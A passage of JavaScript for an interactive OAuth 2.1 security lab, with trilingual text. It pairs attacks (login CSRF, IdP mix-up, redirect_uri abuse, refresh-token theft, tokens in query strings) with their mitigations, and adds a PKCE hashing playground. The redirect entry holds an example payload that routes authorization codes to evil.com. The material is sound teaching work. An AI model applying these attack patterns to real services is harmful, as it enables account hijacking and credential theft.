        o21Title: t('Mandatory PKCE (S256) Cryptographically Binds Code to Initiator', '強制 PKCE (S256) 以密碼學將授權碼鎖死給原始發起者', '强制 PKCE (S256) 用密码学将授权码锁死给原始发起方'),
        o21Body: t(
          'OAuth 2.1 requires every Auth Code client to send code_challenge = BASE64URL(SHA256(code_verifier)) at /authorize and prove possession of the raw code_verifier at /token (removing the weak "plain" method). The attacker who intercepted ?code= never saw code_verifier, so /token rejects with 400 invalid_grant.',
          'OAuth 2.1 強制所有授權碼用戶端於 /authorize 送出 code_challenge = BASE64URL(SHA256(code_verifier))，並於 /token 出示明文 code_verifier（且已移除不安全的 plain 方法）。攔截 ?code= 的攻擊者從未取得 code_verifier，換票直接吃 400 invalid_grant。',
          'OAuth 2.1 强制所有授权码客户端在 /authorize 发送 code_challenge = BASE64URL(SHA256(code_verifier))，并在 /token 出示明文 code_verifier（且已移除不安全的 plain 方法）。截获 ?code= 的攻击者从未拿到 code_verifier，换票直接返回 400 invalid_grant。'
        ),
        assertion: 'timingSafeEqual(BASE64URL(SHA256(ASCII(req.code_verifier))), stored.code_challenge) === true'
      },
      csrf: {
        step: t('Step 4 → Step 5 (Callback Reception)', 'Step 4 → Step 5（接收回調參數）', 'Step 4 → Step 5（接收回调参数）'),
        o20Title: t('Login CSRF / Account-Linking Trap', '登入 CSRF／帳號綁定劫持陷阱', '登录 CSRF／账号绑定劫持陷阱'),
        o20Body: t(
          'An attacker starts an OAuth flow on their own account, pauses right before visiting /cb?code=ATTACKER_CODE, and tricks a logged-in victim’s browser (via hidden image or link) into loading that callback URL. Without state/PKCE session binding, the Client links the attacker’s account to the victim’s session!',
          '攻擊者先用自己的帳號發起授權流程，在取得 /cb?code=ATTACKER_CODE 後刻意暫停，再誘騙受害者瀏覽器載入這條回調網址。若用戶端沒將授權請求綁定至當前 Session，受害者的瀏覽器會誤把攻擊者的帳號綁定進自己的會話，導致敏感資料流向攻擊者！',
          '攻击者先用自己的账号发起授权流程，拿到 /cb?code=ATTACKER_CODE 后刻意暂停，再诱骗受害者浏览器加载该回调 URL。若客户端未将授权请求绑定至当前会话，受害者浏览器会误把攻击者账号绑定进自己的会话，导致隐私数据流向攻击者！'
        ),
        o21Title: t('Session-Bound PKCE + Per-Transaction state Verification', '綁定瀏覽器工作階段的 PKCE + 一次性 state 雙重校驗', '绑定浏览器会话的 PKCE + 一次性 state 双重校验'),
        o21Body: t(
          'The Client stores an unpredictable state and code_verifier inside the victim’s HttpOnly, SameSite session cookie before redirecting. When the attacker injects ?code=ATTACKER_CODE, the victim’s session has neither the matching state nor the attacker’s code_verifier — the attack fails at both the Client and the Authorization Server!',
          '用戶端在跳轉前把隨機 state 與 code_verifier 寫入受害者的 HttpOnly SameSite Session。攻擊者注入 ?code=ATTACKER_CODE 時，受害者本地既沒有對應的 state，也沒有攻擊者的 code_verifier——用戶端與授權伺服器雙重封殺！',
          '客户端在跳转前将随机 state 与 code_verifier 写入受害者的 HttpOnly SameSite 会话。攻击者注入 ?code=ATTACKER_CODE 时，受害者本地既没有匹配的 state，也没有攻击者的 code_verifier——客户端与授权服务器双重封杀！'
        ),
        assertion: 'timingSafeEqual(req.query.state, session.oauth_state) && PKCE_bound_to_user_agent_session'
      },
      mixup: {
        step: t('Step 4 → Step 5 (Multi-IdP Callback)', 'Step 4 → Step 5（多 IdP 場景回調）', 'Step 4 → Step 5（多 IdP 场景回调）'),
        o20Title: t('Authorization Server Mix-Up Leaks Honest Code to Evil IdP', '授權伺服器 Mix-Up 攻擊：把誠實 IdP 的授權碼送給惡意伺服器', '授权服务器 Mix-Up 攻击：把诚实 IdP 的授权码送给恶意服务器'),
        o20Body: t(
          'When a Client integrates multiple IdPs and shares one redirect_uri, a compromised IdP-Evil can silently redirect the user to honest IdP-Good during login. When IdP-Good returns ?code=GOOD_CODE, the Client still thinks it is talking to IdP-Evil and dutifully POSTs GOOD_CODE (and even code_verifier!) to IdP-Evil’s /token endpoint!',
          '當用戶端支援多個 IdP 且共用同一條 redirect_uri 時，被攻破的惡意 IdP-Evil 可在登入中途偷偷將瀏覽器重導到誠實的 IdP-Good。當 IdP-Good 回傳 ?code=GOOD_CODE 時，用戶端誤以為這是 IdP-Evil 發的，竟乖乖把 GOOD_CODE 連同 code_verifier 雙手奉上給 IdP-Evil 的 /token 端點！',
          '当客户端接入多个 IdP 且共用同一条 redirect_uri 时，被攻破的恶意 IdP-Evil 可在登录中途悄悄把浏览器重定向至诚实的 IdP-Good。当 IdP-Good 返回 ?code=GOOD_CODE 时，客户端误以为来自 IdP-Evil，竟把 GOOD_CODE 连同 code_verifier 拱手送给 IdP-Evil 的 /token 端点！'
        ),
        o21Title: t('RFC 9207 iss Parameter Validation (or Per-AS Distinct redirect_uri)', '強制校驗 RFC 9207 iss 參數（或為每個 AS 配置專屬 redirect_uri）', '强制校验 RFC 9207 iss 参数（或为每个 AS 配置专属 redirect_uri）'),
        o21Body: t(
          'RFC 9700 & OAuth 2.1 incorporate RFC 9207: every authorization response includes iss=https://honest-idp.example. Before redeeming code, the Client checks req.query.iss === session.expected_issuer. Because honest-idp !== evil-idp, the Client immediately aborts without ever leaking code or code_verifier!',
          'RFC 9700 與 OAuth 2.1 納入 RFC 9207：每次授權回調都附上 iss=https://honest-idp.example。用戶端換票前核對 req.query.iss === session.expected_issuer；發現 honest-idp ≠ evil-idp 時立即中止，授權碼與 code_verifier 絲毫不洩！',
          'RFC 9700 与 OAuth 2.1 纳入 RFC 9207：每次授权回调都附带 iss=https://honest-idp.example。客户端换票前核对 req.query.iss === session.expected_issuer；发现 honest-idp ≠ evil-idp 时立即中止，授权码与 code_verifier 毫发无损！'
        ),
        assertion: 'req.query.iss === session.expected_as_issuer // RFC 9207 (or distinct redirect_uri per AS)'
      },
      redirect: {
        step: t('Step 2 → Step 4 (redirect_uri Validation)', 'Step 2 → Step 4（redirect_uri 比對）', 'Step 2 → Step 4（redirect_uri 比对）'),
        o20Title: t('Wildcard redirect_uri + Open Redirector Chains Steal Codes', '萬用字元 redirect_uri 結合站內跳轉漏洞竊取授權碼', '通配符 redirect_uri 结合站内跳转漏洞窃取授权码'),
        o20Body: t(
          'RFC 6749 allowed partial or prefix redirect_uri matching (e.g., https://app.example.com/*). Attackers point redirect_uri to an open redirector or path traversal (/cb/../out?next=https://evil.com), causing the AS to send ?code= (or #access_token=) straight onto evil.com via Referer or redirect chain!',
          'RFC 6749 當年允許前綴或萬用字元比對（如 https://app.example.com/*）。攻擊者將 redirect_uri 指向站內某個重導頁面或路徑穿越（/cb/../go?next=https://evil.com），讓授權伺服器把 ?code=（或舊版 #access_token=）順著重導或 Referer 直接送到攻擊者主機！',
          'RFC 6749 当年允许前缀或通配符匹配（如 https://app.example.com/*）。攻击者将 redirect_uri 指向站内开放重定向或路径穿越（/cb/../go?next=https://evil.com），诱导授权服务器把 ?code=（或旧版 #access_token=）顺着跳转或 Referer 直接送往攻击者服务器！'
        ),
        o21Title: t('Strict Exact String Matching for redirect_uri (Zero Wildcards)', '強制精確字串逐字比對 redirect_uri（全面禁止萬用字元）', '强制精确字符串逐字比对 redirect_uri（全面禁止通配符）'),
        o21Body: t(
          'OAuth 2.1 & RFC 9700 §4.1.3 mandate exact byte-for-byte string comparison of redirect_uri (only localhost native-app loopback ports per RFC 8252 allow variable port numbers). Any path traversal, extra query parameter, or subdomain mismatch is rejected immediately without redirecting.',
          'OAuth 2.1 與 RFC 9700 §4.1.3 強制規定 redirect_uri 必須逐字元精確比對（僅 RFC 8252 本機原生 App 的 loopback 埠號例外）。任何路徑穿越、多餘參數或子網域變造都會立刻遭到拒絕且不觸發重導。',
          'OAuth 2.1 与 RFC 9700 §4.1.3 强制要求 redirect_uri 必须逐字符精确比对（仅 RFC 8252 本地原生 App 的 loopback 端口例外）。任何路径穿越、多余参数或子域名篡改都会被直接拒绝且绝不重定向。'
        ),
        assertion: 'registered_redirect_uris.includes(req.query.redirect_uri) // exact string match, no regex/prefix'
      },
      rtreplay: {
        step: t('Step 9 (Refresh Token Lifecycle)', 'Step 9（Refresh Token 續期生命週期）', 'Step 9（Refresh Token 续期生命周期）'),
        o20Title: t('Stolen Long-Lived Refresh Token Gives Silent Permanent Access', '靜態長效 Refresh Token 被偷 → 攻擊者無聲無息永久存取', '静态长效 Refresh Token 被盗 → 攻击者悄无声息永久访问'),
        o20Body: t(
          'In classic OAuth 2.0, public clients often received a static, reusable 30-to-90-day refresh_token. If XSS or device extraction copied it once, the attacker could silently mint brand-new access tokens for months without ever alerting the legitimate user or the Authorization Server.',
          '傳統 OAuth 2.0 常發給公開用戶端可重複使用 30–90 天的靜態 Refresh Token。一旦被 XSS 或惡意程式複製一份，攻擊者未來數個月都能默默持續換發新的 Access Token，合法用戶與伺服器完全毫無察覺。',
          '传统 OAuth 2.0 常向公开客户端签发可重复使用 30–90 天的静态 Refresh Token。一旦被 XSS 或恶意程序复制一份，攻击者未来数月都能默默持续换发新 Access Token，合法用户与服务端完全无感知。'
        ),
        o21Title: t('Sender-Constrained (DPoP / mTLS) OR One-Time Rotation + Reuse Revocation', '強制「發送者綁定 (DPoP / mTLS)」或「一次性輪換 + 重用全族撤銷」', '强制「发送者绑定 (DPoP / mTLS)」或「一次性轮换 + 重用全族吊销」'),
        o21Body: t(
          'OAuth 2.1 requires public-client refresh tokens to be either cryptographically bound to the client’s private key (DPoP RFC 9449 / mTLS RFC 8705) OR strictly one-time-use rotated so any replay of a spent refresh token immediately revokes the entire token family. RFC 10017 also mandates absolute + idle lifetime caps for browser clients.',
          'OAuth 2.1 強制公開用戶端的 Refresh Token 必須二選一：要嘛以密碼學綁定私鑰（DPoP RFC 9449／mTLS RFC 8705），要嘛強制一次性輪換，只要偵測到已用過的 RT 重送就立即整族撤銷！RFC 10017 並要求瀏覽器端加上絕對壽命與閒置逾時上限。',
          'OAuth 2.1 强制公开客户端的 Refresh Token 必须二选一：要么通过密码学绑定私钥（DPoP RFC 9449／mTLS RFC 8705），要么强制一次性轮换，一旦检测到旧 RT 重放立即整族吊销！RFC 10017 还要求浏览器端加上绝对有效期与空闲超时上限。'
        ),
        assertion: 'rt.bound_to_sender_key (DPoP/mTLS) || (rt.one_time_use && onReuse(revokeFamily(rt.family_id)))'
      },
      queryleak: {
        step: t('Step 8 (Resource Server Request)', 'Step 8（呼叫資源伺服器 API）', 'Step 8（调用资源服务器 API）'),
        o20Title: t('?access_token= in URL Leaks Into Logs, Proxies, History & Referer', '?access_token= 放進網址參數，外洩到伺服器日誌、Proxy 與 Referer', '?access_token= 放进 URL 参数，泄露至服务器日志、代理与 Referer'),
        o20Body: t(
          'RFC 6750 §2.3 originally permitted passing Bearer tokens in URI query strings (GET /api/me?access_token=eyJ...). Every reverse proxy, CDN access log, APM trace, browser history entry, and outbound Referer header recorded live credentials in plaintext!',
          '舊版 RFC 6750 §2.3 曾允許把 Bearer Token 塞在 URL 查詢參數（GET /api/me?access_token=eyJ...）。這導致 Nginx／CDN 存取日誌、APM 追蹤系統、瀏覽器歷史與外連 Referer 標頭全面以明文記錄活生生的憑證！',
          '旧版 RFC 6750 §2.3 曾允许把 Bearer Token 塞在 URL 查询参数（GET /api/me?access_token=eyJ...）。这导致 Nginx／CDN 访问日志、APM 链路追踪、浏览器历史记录与外链 Referer 请求头全部明文记录真实凭据！'
        ),
        o21Title: t('URI Query String Bearer Tokens Strictly Banned (Header Only + BFF)', '嚴格禁止 URL 查詢參數夾帶 Token（僅限 Authorization 標頭 + BFF）', '严禁 URL 查询参数携带 Token（仅限 Authorization 请求头 + BFF）'),
        o21Body: t(
          'OAuth 2.1 & RFC 9700 §4.3.2 completely prohibit sending access tokens in URI query parameters. Clients must send tokens in the Authorization HTTP request header (Bearer or DPoP), and high-security web apps should keep tokens entirely off the browser using RFC 10017’s Backend-For-Frontend (BFF) pattern.',
          'OAuth 2.1 與 RFC 9700 §4.3.2 徹底刪除並禁止於 URI 查詢參數傳送 Access Token。用戶端僅能使用 Authorization HTTP 標頭（Bearer 或 DPoP）；高敏網頁應用並應採納 RFC 10017 BFF 模式，讓 Token 永不落地瀏覽器。',
          'OAuth 2.1 与 RFC 9700 §4.3.2 彻底删除并禁止在 URI 查询参数中传输 Access Token。客户端仅能使用 Authorization HTTP 请求头（Bearer 或 DPoP）；高敏 Web 应用应采用 RFC 10017 BFF 模式，让 Token 永不进入浏览器。'
        ),
        assertion: 'rejectIf(req.query.access_token !== undefined); requireHeader("Authorization", /^(Bearer|DPoP) /)'
      }
    };
  }

  /* ── Web Crypto Helpers for Live PKCE Playground ── */
  function bytesToBase64Url(bytes) {
    let bin = '';
    for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
    return btoa(bin).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/g, '');
  }

  function bytesToHex(bytes) {
    return Array.from(bytes, (b) => b.toString(16).padStart(2, '0')).join('');
  }

  function generateVerifier() {
    const buf = new Uint8Array(32);
    crypto.getRandomValues(buf);
    return bytesToBase64Url(buf); // 43 unreserved chars = 256 bits of entropy
  }

  async function computeS256(str) {
    const data = new TextEncoder().encode(str);
    const hashBuf = await crypto.subtle.digest('SHA-256', data);
    const bytes = new Uint8Array(hashBuf);
    return { hex: bytesToHex(bytes), b64url: bytesToBase64Url(bytes) };
  }

  function isValidVerifier(v) {
    return /^[A-Za-z0-9\-._~]{43,128}$/.test(v);
  }

  /* ── Initialize Lab 01: Packet Debugger + Live PKCE Playground ── */
  function initDebugger(root) {
    const lang = root.getAttribute('data-lang') || 'en';
    const ui = UI[lang] || UI.en;
    const flows = getFlows(lang);

    let currentFlow = 'pkce';
    let stepIdx = 0;
    let timer = null;

    const flowBtns = Array.from(root.querySelectorAll('[data-oa21-flow]'));
    const prevBtn = root.querySelector('[data-oa21-prev]');
    const nextBtn = root.querySelector('[data-oa21-next]');
    const playBtn = root.querySelector('[data-oa21-play]');
    const resetBtn = root.querySelector('[data-oa21-reset]');
    const counterEl = root.querySelector('[data-oa21-counter]');
    const timelineEl = root.querySelector('[data-oa21-timeline]');
    const actorEls = {
      ua: root.querySelector('[data-oa21-actor="ua"]'),
      client: root.querySelector('[data-oa21-actor="client"]'),
      as: root.querySelector('[data-oa21-actor="as"]'),
      rs: root.querySelector('[data-oa21-actor="rs"]')
    };
    const routeEl = root.querySelector('[data-oa21-route]');
    const chanEl = root.querySelector('[data-oa21-channel]');
    const headlineEl = root.querySelector('[data-oa21-headline]');
    const descEl = root.querySelector('[data-oa21-desc]');
    const reqEl = root.querySelector('[data-oa21-req]');
    const resEl = root.querySelector('[data-oa21-res]');
    const secEl = root.querySelector('[data-oa21-sec]');

    function stopAuto() {
      if (timer) {
        clearInterval(timer);
        timer = null;
      }
      if (playBtn) playBtn.textContent = ui.play;
    }

    function renderStep() {
      const steps = flows[currentFlow];
      if (!steps || !steps.length) return;
      if (stepIdx < 0) stepIdx = 0;
      if (stepIdx >= steps.length) stepIdx = steps.length - 1;
      const st = steps[stepIdx];

      if (counterEl) counterEl.textContent = ui.stepOf(stepIdx, steps.length);
      if (prevBtn) prevBtn.disabled = stepIdx === 0;
      if (nextBtn) nextBtn.disabled = stepIdx === steps.length - 1;

      if (timelineEl) {
        timelineEl.innerHTML = '';
        steps.forEach((_, idx) => {
          const b = document.createElement('button');
          b.type = 'button';
          b.className = 'oa21-dot-btn' + (idx === stepIdx ? ' is-active' : idx < stepIdx ? ' is-done' : '');
          b.textContent = String(idx + 1).padStart(2, '0');
          b.setAttribute('aria-label', ui.stepOf(idx, steps.length));
          b.addEventListener('click', () => {
            stopAuto();
            stepIdx = idx;
            renderStep();
          });
          timelineEl.appendChild(b);
        });
      }

      Object.keys(actorEls).forEach((k) => {
        const el = actorEls[k];
        if (!el) return;
        el.classList.remove('is-source', 'is-target');
        if (k === st.from) el.classList.add('is-source');
        if (k === st.to && st.to !== st.from) el.classList.add('is-target');
      });

      const fromLabel = ui.actors[st.from].code;
      const toLabel = ui.actors[st.to].code;
      if (routeEl) {
        routeEl.textContent = st.from === st.to ? `${fromLabel} (INTERNAL)` : `${fromLabel}  ──▶  ${toLabel}`;
      }
      if (chanEl) {
        chanEl.className = 'oa21-channel-pill oa21-channel-pill--' + st.channel;
        chanEl.textContent = ui.channels[st.channel];
      }
      if (headlineEl) headlineEl.textContent = st.title;
      if (descEl) descEl.textContent = st.desc;
      if (reqEl) reqEl.textContent = st.req;
      if (resEl) resEl.textContent = st.res;
      if (secEl) secEl.textContent = ui.secPrefix + st.sec;
    }

    flowBtns.forEach((btn) => {
      btn.addEventListener('click', () => {
        stopAuto();
        currentFlow = btn.getAttribute('data-oa21-flow');
        stepIdx = 0;
        flowBtns.forEach((b) => b.setAttribute('aria-pressed', String(b === btn)));
        renderStep();
      });
    });

    if (prevBtn) prevBtn.addEventListener('click', () => { stopAuto(); stepIdx--; renderStep(); });
    if (nextBtn) nextBtn.addEventListener('click', () => { stopAuto(); stepIdx++; renderStep(); });
    if (resetBtn) resetBtn.addEventListener('click', () => { stopAuto(); stepIdx = 0; renderStep(); });
    if (playBtn) {
      playBtn.addEventListener('click', () => {
        if (timer) {
          stopAuto();
          return;
        }
        const steps = flows[currentFlow];
        if (stepIdx >= steps.length - 1) stepIdx = 0;
        renderStep();
        playBtn.textContent = ui.pause;
        timer = setInterval(() => {
          const s = flows[currentFlow];
          if (stepIdx < s.length - 1) {
            stepIdx++;
            renderStep();
          } else {
            stopAuto();
          }
        }, 2800);
      });
    }

    renderStep();

    /* Live Web Crypto PKCE Playground */
    const verInput = root.querySelector('[data-oa21-pkce-input]');
    const regenBtn = root.querySelector('[data-oa21-pkce-regen]');
    const tamperBtn = root.querySelector('[data-oa21-pkce-tamper]');
    const validMeta = root.querySelector('[data-oa21-pkce-valid]');
    const hexOut = root.querySelector('[data-oa21-pkce-hex]');
    const chalOut = root.querySelector('[data-oa21-pkce-chal]');
    const verifyBar = root.querySelector('[data-oa21-pkce-verify]');

    if (verInput && window.crypto && window.crypto.subtle) {
      let lockedChallenge = '';
      let originalVerifier = verInput.value || 'dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk';
      let isTampered = false;

      async function updatePkce(lockNewChallenge) {
        const val = verInput.value;
        const ok = isValidVerifier(val);
        if (validMeta) validMeta.textContent = ok ? ui.pkceValid(val.length) : ui.pkceInvalid(val.length);

        const { hex, b64url } = await computeS256(val);
        if (lockNewChallenge || !lockedChallenge) {
          lockedChallenge = b64url;
          originalVerifier = val;
          isTampered = false;
          if (tamperBtn) tamperBtn.textContent = ui.tamperBtn;
        }
        if (hexOut) hexOut.textContent = hex;
        if (chalOut) chalOut.textContent = lockedChallenge;

        const match = ok && b64url === lockedChallenge;
        if (verifyBar) {
          verifyBar.classList.toggle('is-fail', !match);
          verifyBar.textContent = match ? ui.verifyPass : ui.verifyFail;
        }
      }

      verInput.addEventListener('input', () => {
        if (!isTampered) {
          updatePkce(true);
        } else {
          updatePkce(false);
        }
      });

      if (regenBtn) {
        regenBtn.addEventListener('click', () => {
          verInput.value = generateVerifier();
          updatePkce(true);
        });
      }

      if (tamperBtn) {
        tamperBtn.addEventListener('click', () => {
          if (!isTampered) {
            isTampered = true;
            const last = originalVerifier.slice(-1);
            const flipped = last === 'X' ? 'Y' : 'X';
            verInput.value = originalVerifier.slice(0, -1) + flipped;
            tamperBtn.textContent = ui.restoreBtn;
            updatePkce(false);
          } else {
            isTampered = false;
            verInput.value = originalVerifier;
            tamperBtn.textContent = ui.tamperBtn;
            updatePkce(false);
          }
        });
      }

      updatePkce(true);
    }
  }

  /* ── Initialize Lab 02: Threat & Defense Matrix ── */
  function initThreats(root) {
    const lang = root.getAttribute('data-lang') || 'en';
    const ui = UI[lang] || UI.en;
    const threats = getThreats(lang);

    const btns = Array.from(root.querySelectorAll('[data-oa21-threat]'));
    const stepEl = root.querySelector('[data-oa21-t-step]');
    const o20Title = root.querySelector('[data-oa21-t-o20-title]');
    const o20Body = root.querySelector('[data-oa21-t-o20-body]');
    const o21Title = root.querySelector('[data-oa21-t-o21-title]');
    const o21Body = root.querySelector('[data-oa21-t-o21-body]');
    const assertEl = root.querySelector('[data-oa21-t-assert]');

    function render(key) {
      const item = threats[key];
      if (!item) return;
      if (stepEl) stepEl.textContent = `${ui.vulnStep}: ${item.step}`;
      if (o20Title) o20Title.textContent = item.o20Title;
      if (o20Body) o20Body.textContent = item.o20Body;
      if (o21Title) o21Title.textContent = item.o21Title;
      if (o21Body) o21Body.textContent = item.o21Body;
      if (assertEl) assertEl.textContent = item.assertion;
    }

    btns.forEach((btn) => {
      btn.addEventListener('click', () => {
        const key = btn.getAttribute('data-oa21-threat');
        btns.forEach((b) => b.setAttribute('aria-pressed', String(b === btn)));
        render(key);
      });
    });

    render('intercept');
  }

  function boot() {
    document.querySelectorAll('[data-oa21-debugger]').forEach(initDebugger);
    document.querySelectorAll('[data-oa21-threats]').forEach(initThreats);
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', boot);
  } else {
    boot();
  }
})();
